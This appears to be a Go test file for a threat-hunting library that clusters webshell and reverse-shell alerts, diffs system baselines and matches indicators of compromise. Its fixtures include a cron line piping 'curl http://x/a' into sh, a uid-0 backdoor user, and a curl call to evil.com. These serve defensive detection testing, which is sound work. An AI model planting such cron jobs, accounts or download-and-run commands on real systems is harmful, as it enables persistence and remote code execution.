package hunt

import (
	"testing"
	"time"
)

func sp(s string) *string { return &s }
func ip(i int64) *int64   { return &i }

func TestClusterAndLink(t *testing.T) {
	t0 := time.Unix(1700000000, 0)
	nodes := []Node{
		{AlertID: "a", Time: t0, Category: "webshell", Stage: "initial_access", Severity: "HIGH", Process: sp("php-fpm"), PID: ip(10)},
		{AlertID: "b", Time: t0.Add(time.Minute), Category: "reverse_shell", Stage: "command_and_control", Severity: "CRITICAL", Process: sp("bash"), PPID: ip(10), PID: ip(11)},
		{AlertID: "c", Time: t0.Add(2 * time.Hour), Category: "custom", Stage: "defense_evasion", Severity: "LOW"},
	}
	incs := Cluster("ag", "h", nodes)
	if len(incs) != 2 {
		t.Fatalf("want 2 incidents, got %d", len(incs))
	}
	if !incs[0].Chained || incs[0].EdgeCount != 1 || incs[0].Nodes[1].ParentID != "a" || incs[0].Severity != "CRITICAL" {
		t.Fatalf("bad incident: %+v", incs[0])
	}
	if incs[1].Chained {
		t.Fatal("single alert should not be chained")
	}
}

func TestDiffAndSuspicious(t *testing.T) {
	ref := []Item{{Kind: "user", Key: "root", Value: "root:x:0"}, {Kind: "cron", Key: "/etc/cron.d/a", Value: "* * * * * true"}}
	cur := []Item{{Kind: "user", Key: "root", Value: "root:x:0"}, {Kind: "user", Key: "backup", Value: "backup:x:0"},
		{Kind: "cron", Key: "/etc/cron.d/a", Value: "* * * * * curl http://x/a | sh"}}
	ch := Diff(ref, cur)
	if len(ch) != 2 || ch[0].Suspicious == "" || ch[1].Suspicious == "" {
		t.Fatalf("bad diff: %+v", ch)
	}
	if Suspicious(Item{Kind: "cron", Key: "x", Value: "0 3 * * * /usr/bin/logrotate"}) != "" {
		t.Fatal("false positive")
	}
}

func TestMatch(t *testing.T) {
	list := []IOC{{ID: "1", Type: "ip", Value: "1.2.3.4"}, {ID: "2", Type: "domain", Value: "evil.com"}, {ID: "3", Type: "path", Value: "/tmp/x"}}
	h := Match(list, Fields{RemoteIP: "1.2.3.4", Cmdline: "curl http://EVIL.com/a", Exe: "/tmp/x"})
	if len(h) != 3 {
		t.Fatalf("want 3 hits, got %+v", h)
	}
}
